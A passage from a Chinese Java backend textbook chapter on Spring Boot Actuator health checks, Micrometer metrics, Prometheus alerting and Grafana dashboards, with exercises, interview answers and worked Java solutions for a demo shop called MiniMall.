        exclude: env,heapdump
  endpoint:    health:
      show-details: when-authorized
```

**练习 54-7**　下面的代码有什么问题？如果平台有 10 万个用户、500 种优惠券，最坏情况下会产生多少条时 间序列？应该怎样改？

**Java**

```
public void use(Long userId, String couponCode) {    Counter.builder("minimall.coupon.used")
            .tag("userId", userId.toString())            .tag("coupon", couponCode)
            .register(registry)            .increment();
```

 ` // ...  `_核销优惠券_ }

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

**练习 54-8**　根据 54.5.5 节的真实输出（成功下单： le="0.05" 为 5， le="0.1" 、 le="0.3" 、 le="1.0" 、 le="+Inf" 都是 6， \_count 为 6， \_sum 为 0.1807755）回答：（1）平均下单耗时是多少？（2）300 毫秒 内完成的比例是多少？（3）按 histogram\_quantile 的插值规则，P90 大约是多少？（4）如果把计数器命名 为 minimall.orders.created ，Prometheus 中的名字是什么？

### 练习 54-9　下面的健康指示器被加入了 readiness 组（ include: readinessState,db,inventoryService ）。找出其中的问题。

**Java**

@Component public class InventoryServiceHealthIndicator implements HealthIndicator {

 private final RestClient restClient = RestClient.create("http://inventory:8080");

 @Override public Health health() {

 try { String body = restClient.get().uri("/api/inventory/full-check")

 .retrieve().body(String.class); return Health.up().withDetail("response", body).build();

 } catch (Exception e) { return Health.down(e).build();

 } }

}

### 三、编程练习

### 练习 54-10　为 MiniMall 的取消订单功能增加指标 minimall.orders.cancelled ，标签 source 区分用户 取消（ USER ）、超时自动取消（ TIMEOUT ）和管理员取消（ ADMIN ），三种取值都要预先注册。用 SimpleMeterRegistry 写一个单元测试。

### 练习 54-11　增加一个 Gauge minimall.orders.pending.payment ，表示待支付订单数。要求：不能在 Gauge 的取值函数里查数据库；每 30 秒刷新一次。思考：部署 3 个实例时，在 Grafana 中应该用 sum 还 是 max 聚合它？

### 练习 54-12　用 MeterFilter Bean 完成两件事：为所有指标加上公共标签 region=cn-east-1 ；不再产生

### 任何以 tomcat.sessions 开头的指标。

### 练习 54-13　写出两条 PromQL：（1）过去 10 分钟的下单成功率（成功次数 /（成功次数 + 失败次 数）），并据此写一条“成功率低于 95% 持续 10 分钟”的告警规则；（2）每个实例每秒花在 GC 停顿上的 时间。

### 四、调试练习

### 练习 54-14　同事在 ProductService.getProduct 上加了 @Timed("minimall.products.query") ，项目中有 spring-boot-starter-aop ，可 /actuator/metrics 中始终没有这个指标，访问

### /actuator/metrics/minimall.products.query 返回 404。另外，同一个类中的 listRecommended() 方法通过 this.getProduct(id) 逐个查询商品，这些调用也需要计时。请排查并修复。

### 练习 54-15　运维同学调用 POST /actuator/loggers/com.example.minimall.service ，请求体

### {"configuredLevel":"VERBOSE"} ，得到了 500，日志中出现一条带堆栈的 ERROR（真实输出，节选，长行

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

### 已折行）：

ERROR ... c.e.m.exception.GlobalExceptionHandler : unexpected error, path=/actuator/loggers/com.example.minimall.service

org.springframework.boot.actuate.endpoint.web.servlet.AbstractWebMvcEndpointHandlerMapping $InvalidEndpointBadRequestException: 400 BAD\_REQUEST "Parameter mapping failure"

### 明明是参数错误，为什么返回 500？会对监控造成什么影响？怎样修复？

**练习 54-16**　为了安全，团队把管理端点改到了 management.server.port=8081 。上线后 Kubernetes 中的 Pod 不断重启， kubectl describe pod 显示存活探针失败，探针配置为 httpGet: path: /actuator/health/liveness, port: 8080 。作者在本机复现时，业务端口上的 /actuator/health 返回 404。 分析原因并给出两种修复方式。

### 练习 54-17　为了让就绪检查包含数据库，同事写了

### management.endpoint.health.group.readiness.include: readinessState,mysql ，应用无法启动（真实输 出，最后一行较长，已折行）：

APPLICATION FAILED TO START

Description:

Included health contributor 'mysql' in group 'readiness' does not exist

Action:

Update your application to correct the invalid configuration. You can also set 'management.endpoint.health.validate-group-membership' to false to disable the validation.

### 为什么会这样？怎样找到正确的组件名？是否应该把 validate-group-membership 设为 false ？

## 五、实践任务

**练习 54-18**　为你的项目（或本章的 MiniMall 工程）做一次“依赖故障演练”：依次停掉 Redis、 RabbitMQ、模拟的支付服务和 MySQL，记录每种情况下 /actuator/health 、 /livez 、 /readyz 的状态码 以及商品查询、下单两个接口的表现，整理成一张表，并判断它们是否符合你的设计。 **练习 54-19**　（需要 Docker）用配套源码中的 monitoring/compose.yaml 启动 Prometheus、 Alertmanager 与 Grafana，确认 Targets 页面中的 minimall 为 UP，打开看板。用循环的 curl 或压测工具 制造持续流量，再故意制造一段 5xx（例如停掉 MySQL），观察 MiniMallHighErrorRate 告警从 Pending 变为 Firing 再到恢复的全过程，记录时间线。最后把这次演练当成一次真实故障，按 54.12.1 节的七个步骤 写一份简短的记录：时间线、看指标圈定的范围、止血动作，以及复盘。

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

## 54.14 迷你项目：为 MiniMall 增加健康检查、业务指标与 Grafana 看 板

### 需求

MiniMall 即将上线。运维团队要求：负载均衡与容器编排有可靠的探针；Prometheus 能抓取到下单相关的 业务指标；有一个打开就能判断“系统是否正常”的看板；出现故障时能自动告警。

### 功能清单

1. 健康检查：开启存活、就绪探针，就绪只包含 `readinessState` 与 `db` ；在业务端口上提供

`/livez` 、 `/readyz` ；自定义 `PaymentChannelHealthIndicator` 。

2. 管理端点：只暴露 `health` 、 `info` 、 `metrics` 、 `prometheus` 、 `loggers` ；使用独立的管理端口；除 `health` 、 `info` 、 `prometheus` 外都要求运维角色。
3. 3 个业务指标：下单成功数 `minimall.orders.placed` （Counter）、按原因区分的下单失败数

`minimall.orders.failed` （Counter，标签 `reason` ）、下单耗时 `minimall.orders.create.duration` （Timer，标签 `outcome` ，带 SLO 桶）。

4. 监控配置：Prometheus 抓取配置、至少 4 条告警规则、Grafana 数据源与看板的 provisioning 文件， 一个 `compose.yaml` 一键启动。

### 技术要求

- Spring Boot 3.5.16、 `spring-boot-starter-actuator` 、 `micrometer-registry-prometheus` 。
- 指标在事务提交后记录；标签只使用有限取值；用 `SimpleMeterRegistry` 写单元测试。
- 看板至少 6 个面板，覆盖四个黄金信号和下单业务；看板 JSON 纳入版本控制。
- 所有密码来自环境变量，默认值只用于本地开发。

### 实现步骤提示

1. 从本章的配套工程 `ch54-actuator-metrics` 出发，或者在自己的 MiniMall 工程中按 54.3.5 节加入

`SecurityConfig` 与管理端口配置。

2. 按 54.4.4、54.4.5 节实现指示器与健康组，按 54.5.4 节实现 `OrderMetrics` 并接入 `OrderService` 。
3. 启动应用，用 54.5.5 节的方法核对 `/actuator/prometheus` 中的实际名字，再编写 PromQL。
4. 参考 54.6 与 54.10 节编写 `prometheus.yml` 、 `alert-rules.yml` 、 `alertmanager.yml` 和 Grafana provisioning 文件；看板可以先在 Grafana 界面中搭好，再导出 JSON 放进仓库。
5. 用 YAML、JSON 解析器检查所有配置文件的语法；有 Docker 的话完成练习 54-19。

### 验收标准

1. Redis 未启动时： `/actuator/health` 返回 503， `/readyz` 、 `/livez` 返回 200；数据源不可用时 `/readyz` 返回 503、 `/livez` 仍为 200。
2. 业务端口上访问 `/actuator/health` 返回 404；管理端口上匿名访问 `/actuator/metrics` 返回 401，运维

账号可以访问。

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

3. 下单一次成功、一次库存不足后， `/actuator/prometheus` 中出现 `minimall_orders_placed_total` 、 `minimall_orders_failed_total{reason="INSUFFICIENT_STOCK"}` 与

`minimall_orders_create_duration_seconds_bucket` ，数值与操作一致。

4. 停掉模拟的支付服务后，运维账号看到 `paymentChannel` 为 DOWN，而就绪检查仍为 200。
5. 单元测试通过，覆盖成功与失败两条路径。
6. 所有 YAML、JSON 配置能被解析；看板引用的指标名都能在 `/actuator/prometheus` 中找到。

### 扩展挑战

1. 为下单成功率定义 SLO（例如 99.5%），实现 54.10.2 节的燃烧率告警（1 小时与 5 分钟两个窗口）。
2. 引入 Micrometer Tracing 与 Zipkin（需要 Docker），在看板的延迟面板上配置 exemplar（随直方图 样本一起记录下来的某次请求的 traceId），从一个慢请求直接跳到它的链路。
3. 引入 Loki 与 Grafana Alloy，在同一个 Grafana 中按 traceId 联查日志。
4. 增加一个面板，显示 `hikaricp_connections_usage_seconds_max` ，并解释它在 54.12.2 节的故障中会怎样

变化。

### 54.15 面试题

### 初级 Beginner

**Q1. 你会怎样监控一个 Spring Boot 应用？**

**参考答案：** 分三层。第一层是应用自身的数据：引入 Spring Boot Actuator 提供健康检查和管理端点，用

Micrometer 记录指标，加上 `micrometer-registry-prometheus` 暴露 `/actuator/prometheus` ；日志用 SLF4J + Logback 输出结构化 JSON，每行带 traceId。第二层是采集与展示：Prometheus 定期抓取指标， Grafana 画看板；日志采集到 ELK 或 Loki；微服务中再用 Micrometer Tracing 把链路发到 Zipkin 等系统。 第三层是告警：在 Prometheus 中按错误率、延迟、实例存活等写告警规则，由 Alertmanager 分组、路由 到值班人员。另外，负载均衡和 Kubernetes 使用 liveness、readiness 探针。

**考察点：** 是否有“指标、日志、链路、告警、健康检查”的整体概念，而不是只会说“看日志”。

**Q2. Actuator 有哪些常用端点？怎样保证它们的安全？**

**参考答案：** 常用的有 `health` （健康）、 `info` （版本信息）、 `metrics` 与 `prometheus` （指标）、 `loggers`

（查看和修改日志级别）、 `env` 、 `configprops` （配置）、 `beans` 、 `conditions` 、 `mappings` 、 `threaddump` 、 `heapdump` 等。默认只通过 HTTP 暴露 `health` 。安全措施有三层：只暴露需要的端点（白名单，绝不用 `"*"` ）， `heapdump` 、 `shutdown` 保持 `access: none` ；用 Spring Security 只放行 `health` ，其他端点要求运维 角色，健康细节用 `show-details: when-authorized` ；用 `management.server.port` 把管理端点放到只在内网 开放的端口上，Nginx 不转发 `/actuator` 。因为 `heapdump` 中含有内存里的所有密码， `env` 可能显示配置 值，这两个端点泄露后果最严重。

**考察点：** 是否知道默认暴露范围、敏感端点的风险，以及“暴露、认证、网络隔离”三层防护。

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

**Q3. 什么是可观测性？三支柱分别是什么？** **参考答案：** 可观测性是指只通过系统输出的数据就能推断内部状态、回答事先没有预料到的问题的能力。三 支柱是指标、日志和链路追踪：指标是聚合的数值时间序列，成本低，用于发现问题、看趋势、告警；日志记 录单个事件的细节，用于定位根因；链路追踪记录一个请求跨越各个服务与组件的路径和耗时，用于找出慢在 哪一段。三者通过时间和 traceId 关联起来。

**考察点：** 能否说清三者各自擅长什么，而不是只背出三个名词。

### 中级 Intermediate

**Q4. liveness 和 readiness 有什么区别？Redis 宕机应该影响哪一个？** **参考答案：** liveness 回答“进程还能不能正常工作”，失败会被重启；readiness 回答“现在能不能接流 量”，失败只是从负载均衡中摘除。liveness 不应该检查任何外部依赖，否则依赖一抖动所有实例一起重启， 形成重启风暴。Redis 宕机时，如果缓存有降级方案，两者都不应该失败，只让整体健康为 DOWN 并告警； 如果 Redis 是硬依赖（没有它什么都做不了），可以放进 readiness，但要意识到它是所有实例共享的依赖， 会让所有实例同时下线。Spring Boot 中用 `management.endpoint.health.group.readiness.include` 指定就 绪组的成员。

**考察点：** 是否理解两种探针失败后的不同后果，以及共享依赖进入探针的风险。

**Q5. Counter、Gauge、Timer 有什么区别？各举一个例子。** **参考答案：** Counter 是只增不减的累计计数，例如下单成功数，查询时用 `rate` 或 `increase` 看变化速度； Gauge 是抓取时读取的当前值，可增可减，例如在途请求数、队列长度、连接池活跃连接数；Timer 记录事 件的次数、总耗时和最大值，可以带直方图，例如接口耗时、下单耗时。还有 DistributionSummary，用于 非时间值的分布，例如订单金额。常见陷阱：Gauge 对被测对象是弱引用，对象被回收后变成 NaN； Counter 名字不要以 `created` 、 `info` 等保留词结尾。

**考察点：** 能否根据问题选择正确的指标类型，并知道一两个实际的坑。

**Q6. 什么是标签基数爆炸？怎样避免？** **参考答案：** 一个指标的时间序列数等于各标签取值个数的乘积。如果把用户 id、订单号、完整 URL 这类无界 取值作为标签，序列数会随用户和请求无限增长，Prometheus 的内存和存储被耗尽，查询变慢，甚至抓取超 时。避免方法：标签只用有限、可枚举的值（状态码、接口模板、错误码）；HTTP 客户端使用 URI 模板； 明细信息放到日志和链路中；用 `MeterFilter.maximumAllowableTags` 兜底，Spring Boot 也默认把 `uri` 标 签限制为 100 个取值。作者实测，200 个用户各下一单就产生了 200 条序列。

**考察点：** 是否理解监控系统的成本模型，以及指标与日志的分工。

**Q7. 为什么用 P99 而不是平均响应时间？histogram\_quantile 是怎么算的？** **参考答案：** 平均值会被大量快速请求“稀释”，掩盖少数非常慢的请求，而用户的不满恰恰来自这些慢请 求；P99 表示 99% 的请求都比它快，更能反映尾部体验。Prometheus 的直方图记录每个桶（ `le` 表示“小 于等于”）中的累计次数， `histogram_quantile(0.99, sum by (le) (rate(x_bucket[5m])))` 先算出各桶的速

| Java 后端开发完整自学教材 · 第四卷 | 第 54 章 监控与可观测性 |
| --- | --- |
| 率并跨实例相加，再找到排名所在的桶，在桶内线性插值得到估计值，误差不超过桶的宽度。应用内用 |  |
| `publishPercentiles` |  算好的百分位不能跨实例聚合，所以推荐直方图。 |

**考察点：** 是否理解分位数的意义、估算原理与聚合性。

### 实践 Practical

**Q8. 你在项目中会重点关注哪些指标？** **参考答案：** 先看黄金信号：延迟（接口 P95/P99，成功与失败分开）、流量（QPS）、错误（5xx 比例、业 务失败数）、饱和度。然后是资源：JVM 的 GC 后老年代占用（ `jvm_memory_usage_after_gc` ）、GC 停顿时 间、线程数与 BLOCKED 线程；连接池的 `hikaricp_connections_pending` 、 `active` 、 `timeout_total` ； CPU、磁盘剩余空间；进程运行时长（判断是否重启）；ERROR 日志数量。最后是业务指标，例如下单成功 数、按原因分类的下单失败数、支付成功率，这些往往最能直接反映用户是否受影响。

**考察点：** 指标清单是否有层次，能否说出具体的指标名，以及业务指标的意识。

**Q9. 怎样自定义一个业务指标，并在 Grafana 中展示？** **参考答案：** 在一个专门的类（如 `OrderMetrics` ）中注入 `MeterRegistry` ，用

`Counter.builder("minimall.orders.placed").register(registry)` 创建指标，在事务提交之后调用 `increment()` ；失败原因作为有限取值的标签并预先注册；耗时用 `Timer.Sample` 或 `@Timed` （需要开启 `management.observations.annotations.enabled` ）。然后到 `/actuator/prometheus` 核对实际名字（Counter 会加 `_total` ），用 `sum(rate(minimall_orders_placed_total[5m])) * 60` 之类的 PromQL 在 Grafana 中建 面板，看板 JSON 通过 provisioning 纳入版本控制。最后用 `SimpleMeterRegistry` 为指标写单元测试。 **考察点：** 能否讲清从埋点、命名、暴露、查询到展示和测试的完整链路。

**Q10. 怎样在不重启的情况下打开某个类的 DEBUG 日志？有什么风险？** **参考答案：** 暴露 Actuator 的 `loggers` 端点后， `POST /actuator/loggers/{`包名或类名} ，请求体 `{"configuredLevel":"DEBUG"}` ，返回 204 即生效；排查完用 `{"configuredLevel":null}` 恢复继承。例如把 `com.example.minimall.mapper` 调成 DEBUG，就能看到 MyBatis 打印的每条 SQL 和参数。风险与注意：修 改只在内存中，重启失效，多实例要逐个修改；DEBUG 日志量大，可能拖慢接口、写满磁盘，还可能带出敏 感数据，所以要尽快恢复；端点必须只对运维开放，写操作的过滤器链要关闭 CSRF，严格的环境可以设为 `read-only` 。

**考察点：** 是否真的在运行时调过日志级别，以及对安全与性能影响的意识。

### 场景 Scenario

**Q11. 线上下单接口突然变慢，你怎么排查？** **参考答案：** 按“告警 → 指标 → 止血 → 日志与链路 → 根因 → 修复 → 复盘”进行。先看看板：是所有接口 变慢还是只有下单，是所有实例还是个别实例，从什么时候开始，是否与发布、流量变化同时发生。再看饱和 度：连接池 `pending` 是否大于 0、 `usage` 是否变长，GC、CPU 是否异常。如果问题与刚才的发布同时出 现，不等查清原因，先抓几次线程转储、查一次锁等待保留现场，然后回滚止血。服务恢复后，再查日志中的 错误和慢请求，用 traceId 看链路，结合保存下来的线程转储、锁等待和慢查询日志定位根因。我在练习中复

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

现过一次：事务里同步调用 1.5 秒的短信接口，连接池耗尽、行锁排队，指标上是 `pending` 9、 `active` 等于 最大值，日志是 `Connection is not available` ，线程转储停在事务内的 HTTP 调用上。修复是把调用移到事 务提交之后异步执行，并设置超时，复盘时补充连接池告警和评审规则。

**考察点：** 是否有系统化的排查顺序，是否知道先止血，能否结合具体指标与工具。

**Q12. 团队的告警太多，大家都不看了，你会怎么改进？** **参考答案：** 先统计过去一段时间每条告警的触发次数、有多少次需要人处理。然后：删除或降级没人处理的 告警，改为只在看板上展示；告警尽量针对用户能感受到的症状（错误率、延迟、可用性），原因类指标放到 看板；给规则加上 `for` ，避免抖动；在 Alertmanager 中按告警名和实例分组，用抑制规则避免一个故障引 发几十条通知；按级别区分通知方式，只有 critical 才在半夜打电话；每条告警都写清负责人和处理手册；引 入 SLO 和燃烧率告警，让告警与用户体验直接挂钩。之后定期回顾。

**考察点：** 是否理解告警疲劳的危害，以及“症状优先、可行动、分级、分组”的原则。

**Q13. 安全扫描报告说公网可以访问 /actuator/env 和 /actuator/heapdump，你会怎么处理？** **参考答案：** 把它当作安全事件处理。立即止血：在网关或 Nginx 上拦截 `/actuator` ，修改配置只暴露必要端 点、 `heapdump` 设为 `access: none` ，紧急发布。评估影响：查访问日志，确认这两个地址是否被外部访问 过；默认 `env` 的值是脱敏的，但只要 `heapdump` 被下载过，就要假定内存中的所有凭据都已泄露——数据库 密码、JWT 密钥、第三方 API 密钥全部轮换，必要时让用户 Token 失效。根治：管理端点改用独立端口，只 在内网开放；用 Spring Security 要求运维角色；在 CI 中加入检查，确保生产配置不含 `"*"` ；定期从公网扫 描。最后写复盘报告。

**考察点：** 是否知道 heapdump 的真实风险，能否按“止血、评估、轮换凭据、根治、复盘”处理安全事 件。

### 54.16 本章小结

- 系统上线后的核心目标是缩短发现时间与恢复时间。可观测性的三支柱各有分工：指标负责发现与圈定范 围，日志负责解释细节，链路追踪负责找出慢在哪一段，三者通过时间与 traceId 关联。
- 健康检查分为存活与就绪：存活失败会重启，所以不检查外部依赖；就绪失败只会摘除流量，只包含硬依 赖。Spring Boot 用健康组实现它们，并可通过 `/livez` 、 `/readyz` 在业务端口上提供。
- Actuator 默认只暴露 `health` 。暴露（exposure）、访问级别（access）、Spring Security 与独立管理 端口是层层叠加的防护； `heapdump` 、 `env` 是泄密的高危入口，Spring Boot 3.5 中 `heapdump` 默认 `access: none` 。
- 整体健康汇总所有指示器，任何一个 DOWN 就是 503，适合告警，不适合给负载均衡用。自定义指示器 要快、要克制地输出细节。
- Micrometer 是指标的门面：Counter 计数、Gauge 读当前值、Timer 计时、DistributionSummary 统 计分布。指标在事务提交后记录；名字避开保留后缀；标签只用有限取值，否则会发生基数爆炸。
- Prometheus 以拉取模型抓取 `/actuator/prometheus` ，用 `rate` 、 `increase` 、 `histogram_quantile` 计算 速率与分位数；先 `rate` 再 `sum` ；Grafana 用 provisioning 把看板纳入版本控制。

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

- 上线后重点看黄金信号（延迟、流量、错误、饱和度），以及 JVM、连接池、系统和业务指标；饱和度往 往最先出现异常。
- 告警以症状为主、分级通知、持续一段时间才触发，避免告警疲劳；SLO 与错误预算把稳定性变成可量化 的权衡。
- `/actuator/loggers` 可以在运行时调整日志级别，用完要立刻恢复，并且必须受到保护。
- 排查线上问题遵循“告警 → 指标 → 止血 → 日志与链路 → 根因 → 修复 → 复盘”，先恢复服务，再追 根因；止血之前先保留现场。

**知识连接** **本章知识的后续应用**

- 第 57 章：调用外部 API 时设置超时、记录 `http.client.requests` 指标，用事件与消息把耗时操作

移出事务。

- 第 58 章：Micrometer Tracing 在微服务之间传播 `traceparent` ，网关与各服务共享一条链路。
- 第 59 章：用 P99、连接池与 GC 指标定位慢接口，压测前后对比看板。
- 第 61 章：把本章的排查流程扩展为完整的故障排查手册。
- 第 65 章：为 LearnHub 配置健康组、业务指标与上线监控。

### 54.17 掌握检查清单（Mastery Checklist）

我能说出指标、日志、链路追踪各自回答的问题，并为一个线上问题选择从哪里入手。

我能解释存活检查与就绪检查失败后的不同后果，并为一个项目决定每个依赖该放在哪里。

我能配置 Actuator 的端点暴露、访问级别、Spring Security 规则和独立管理端口，并用 curl 验证

404、401、200 是否符合预期。

我能说出 `heapdump` 、 `env` 、 `loggers` 被公网访问的后果，并给出处理方案。

我能编写一个自定义 `HealthIndicator` ，设置合理的超时，并决定它是否进入健康组。

我能为一个业务需求选择 Counter、Gauge、Timer 或 DistributionSummary，写出带有限标签的实现 和单元测试。

我能读懂 `/actuator/prometheus` 的输出，说出 `_total` 、 `_bucket` 、 `le` 的含义，并手算一个分位数的近

似值。

我能写出 QPS、错误率、P99、连接池使用率的 PromQL，以及带 `for` 的告警规则。

我能识别标签基数爆炸，并用 URI 模板、删除标签或 `MeterFilter` 修复。

我能在不重启的情况下打开 MyBatis 的 SQL 日志，并在排查后恢复。

我能按七个步骤讲清一次线上故障的排查过程，并说出每一步用到的指标、日志或工具。

### 54.18 练习答案与解析

**练习 54-1 解答**　指标回答“有没有问题、有多严重、趋势如何”，日志回答“某一次具体发生了什么”，链 路追踪回答“一次请求的时间花在了哪一段、经过了哪些服务”。统计次数用指标，原因有三：计数器在内存 中累加，抓取时只传一个数字，成本几乎为零，而数日志要扫描大量文本；指标可以实时画图、直接用于告 警，日志要等人去查；生产环境的日志可能被采样、丢弃或按期删除，数出来的结果不可靠。只有指标无法定

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

位的例子： `minimall_orders_failed_total{reason="INTERNAL_ERROR"}` 突然增长，指标只能告诉你“系统错 误导致的下单失败变多了”，至于是哪个订单、抛了什么异常、发生在哪条 SQL 上，必须查日志中的堆栈， 或者看链路中哪一段报错。

**练习 54-2 解答**　（1）存活检查应该失败。死锁是应用自身无法恢复的状态，重启是正确的补救；所有工作 线程都卡住时，HTTP 探针会超时，连续失败后编排系统重启容器。应用也可以在检测到不可恢复状态时主动 发布 `LivenessState.BROKEN` 。（2）就绪检查失败、存活正常。把预热逻辑放在 `ApplicationRunner` 中， Spring Boot 在它执行完之前保持 `REFUSING_TRAFFIC` ；启动较慢时配合启动探针，避免被存活检查误杀。 （3）就绪检查失败（MiniMall 把数据库放进了就绪组），存活正常：重启解决不了数据库的问题。（4）两 者都不影响，只让整体健康为 DOWN 并告警，应用走降级。（5）就绪检查失败：优雅停机开始时就绪状态 变为 `REFUSING_TRAFFIC` ，健康状态为 `OUT_OF_SERVICE` 、状态码 503，负载均衡器摘除实例；存活检查保持 正常，直到在途请求处理完、进程退出。

**练习 54-3 解答**　exposure 决定“通过 HTTP 能不能看见这个端点”；access 决定“端点允许哪些操作” （ `none` 、 `read-only` 、 `unrestricted` ）；Spring Security 决定“谁可以访问”；独立管理端口决定“从哪 里能访问”。只做一项都不够：只写白名单而没有认证，任何人都能 `POST /actuator/loggers` ；只有认证， 管理端点仍暴露在公网，面临撞库与漏洞利用，凭据一旦泄露就完全失守；只做网络隔离，内网中的其他系 统、服务端请求伪造（SSRF，第 43 章）仍能访问。它们是纵深防御的不同层次，应该叠加使用。 **练习 54-4 解答**　（1）Counter：发送是离散事件，看每分钟发送多少，可加有限的标签如 `result` （成 功、失败）。（2）Gauge：连接数随时增减，关心的是当前值。（3）Timer：需要次数、耗时与分位数，按 `outcome` 区分成功与失败，并配置直方图或 SLO 桶。（4）DistributionSummary， `baseUnit("bytes")` ： 关心的是数量的分布（平均多大、P99 多大），不是时间。（5）Gauge：积压数是当前值。不过它通常不在 应用里统计，而是由 RabbitMQ 自带的 Prometheus 插件提供，Prometheus 直接抓取 RabbitMQ 即可。 **练习 54-5 解答**　平均值把所有请求一视同仁，1,000 个 10 毫秒的请求加上 10 个 5 秒的请求，平均值只有 约 60 毫秒，看起来很健康，但那 10 个用户等了 5 秒；P99 关注的是最慢的那 1%，直接反映尾部体验。分 位数不满足可加性：知道每个实例的 P99，无法算出整体的 P99。直方图输出的是每个桶中的计数，计数可 以跨实例相加，所以可以先 `sum by (le)` 合并所有实例的桶，再用 `histogram_quantile` 计算整体分位数。 **练习 54-6 解答**　（1）除 `env` 、 `heapdump` 之外、访问级别不是 `none` 的端点都会暴露： `beans` 、 `caches` 、 `conditions` 、 `configprops` 、 `health` 、 `info` 、 `loggers` 、 `mappings` 、 `metrics` 、 `prometheus` （有依赖 时）、 `sbom` 、 `scheduledtasks` 、 `threaddump` 等（与 54.3.3 节作者看到的 14 个一致，只是少了 `env` ）。 `heapdump` 被排除了，即使不排除，3.5 中它的默认访问级别也是 `none` ； `shutdown` 同样默认为 `none` ， `"*"` 暴露不了它。（2）得到 401。题目中所有管理端点都要求 `ADMIN` 角色，匿名请求在授权阶段就被拒绝，根 本轮不到 `show-details` 起作用——这意味着负载均衡器和 Kubernetes 的探针会全部失败。应该像 54.3.5 节那样放行 `health` ；放行之后，匿名请求只能看到 `{"status":...}` （开启探针时还有 `groups` ）。 （3） `"*"` 暴露得太多： `beans` 、 `mappings` 、 `conditions` 暴露内部结构， `sbom` 暴露依赖版本，方便攻击者 查找已知漏洞， `loggers` 可写， `caches` 支持 DELETE 清空缓存， `threaddump` 暴露线程与调用栈。安全完全 依赖一层认证。应改为白名单，并使用独立管理端口。

**练习 54-7 解答**　`userId` 是无界标签， `couponCode` 也可能很多。最坏情况下序列数是两个标签取值个数的 乘积：100,000 × 500 = 5,000 万条，远远超出任何 Prometheus 的承受能力；即使每个用户只用过几张 券，也有几十万条。修改：去掉 `userId` ；按用户、按券码分析的需求交给数据库或日志；如果需要区分优惠 券，用取值很少的 `couponType` （例如满减、折扣、免邮），并预先注册：

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

**Java**

private final Map\<CouponType, Counter\> used = new EnumMap\<\>(CouponType.class); _// 构造器中：for (CouponType t : CouponType.values()) { used.put(t, Counter.builder(_

_// "minimall.coupons.used").tag("type", t.name()).register(registry)); }_

public void use(Coupon coupon) { used.get(coupon.type()).increment();

 _// ... 核销优惠券_ }

**练习 54-8 解答**　（1）0.1807755 / 6 ≈ 0.030 秒，约 30 毫秒。（2） le="0.3" 的累计计数 6 除以总数 6，即 100%。（3）排名 0.9 × 6 = 5.4，第一个累计计数达到 5.4 的桶是 le="0.1" （6），下界是上一个桶 的边界 0.05（累计 5），插值得 0.05 + (0.1 − 0.05) × (5.4 − 5) / (6 − 5) = 0.07 秒，约 70 毫秒。有意思 的是，同一组数据的 \_max 只有约 60 毫秒，估算值反而比最大值还大，这正是“误差不超过一个桶的宽度” 的体现：50～100 毫秒这个桶太宽了。（4） minimall\_orders\_total ： \_created 是保留后缀，被去掉后再 加上 \_total （54.5.5 节的实测）。

### 练习 54-9 解答　问题有五个。一是没有超时：在本章工程的类路径下， RestClient.create() 使用 JDK 自

带的 HttpClient（54.12.2 节的线程转储中能看到 JdkClientHttpRequest ），不设置就没有读取超时，库存 服务一旦挂起，健康检查就跟着挂起，探针超时失败。二是调用了一个重量级的 full-check 接口，每个实例 每隔几秒调用一次，健康检查本身给库存服务制造了负载，应改为对方提供的轻量接口（例如它自己的 /readyz ），或者缓存检查结果。三是 withDetail("response", body) 把下游的整个响应体原样输出，可能 很大、可能含敏感数据。四是 Health.down(e) 把异常消息放进细节，常常包含内部主机名和地址。五是最严 重的：它被放进了就绪组。库存服务是所有实例共享的依赖，它一故障，所有 MiniMall 实例同时被摘除，连 不需要库存的商品浏览也无法访问。修改：超时设为 1～2 秒、调用轻量接口、细节只保留状态与耗时、移出 就绪组，只用于整体健康与告警，库存不可用时下单走降级或快速失败。

### 练习 54-10 解答　参考实现（作者编译并运行验证：两次超时取消、一次用户取消后， source="TIMEOUT"

### 的计数为 2.0，三种来源的序列在第一次取消之前就已存在）：

**CancelMetrics.java** **Java**

@Component public class CancelMetrics {

 public enum CancelSource { USER, TIMEOUT, ADMIN }

 private final Map\<CancelSource, Counter\> cancelled = new EnumMap\<\>(CancelSource.class);

 public CancelMetrics(MeterRegistry registry) { for (CancelSource source : CancelSource.values()) {

 cancelled.put(source, Counter.builder("minimall.orders.cancelled") .description("取消的订单数，按来源区分")

 .tag("source", source.name()) .register(registry));

 } }

 public void cancelled(CancelSource source) { cancelled.get(source).increment();

 } }

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

**Java**

@Test void should\_count\_cancellation\_by\_source() {

 SimpleMeterRegistry registry = new SimpleMeterRegistry(); CancelMetrics metrics = new CancelMetrics(registry);

 metrics.cancelled(CancelSource.TIMEOUT);

 assertThat(registry.get("minimall.orders.cancelled").tag("source", "TIMEOUT") .counter().count()).isEqualTo(1.0);

 assertThat(registry.get("minimall.orders.cancelled").tag("source", "USER") .counter().count()).isZero();

}

### 调用位置：用户取消、管理员取消在 OrderService 的取消方法中、事务提交之后调用；超时取消在第 47 章 的延迟消息消费者中调用。

### 练习 54-11 解答　用定时任务刷新一个 AtomicLong ，Gauge 只读它（作者编译验证通过；需要在配置类上 加 @EnableScheduling ）：

**PendingOrderGauge.java** **Java**

@Component public class PendingOrderGauge {

 private final JdbcTemplate jdbcTemplate; private final AtomicLong pending = new AtomicLong();

 public PendingOrderGauge(JdbcTemplate jdbcTemplate, MeterRegistry registry) { this.jdbcTemplate = jdbcTemplate;

 Gauge.builder("minimall.orders.pending.payment", pending, AtomicLong::get) .description("待支付订单数（每 30 秒刷新）")

 .register(registry); }

 @Scheduled(fixedDelay = 30\_000, initialDelay = 5\_000) void refresh() {

 Long count = jdbcTemplate.queryForObject( "SELECT COUNT(\*) FROM orders WHERE status = 'PENDING\_PAYMENT'", Long.class); pending.set(count == null ? 0 : count);

 } }

### pending 是字段，不会被回收。每个实例查的都是同一个数据库，报出的是同一个全局数字，3 个实例用

### sum 会得到 3 倍的错误结果，应该用 max ；更好的做法是只让一个实例或一个独立的任务上报这类全局指 标。

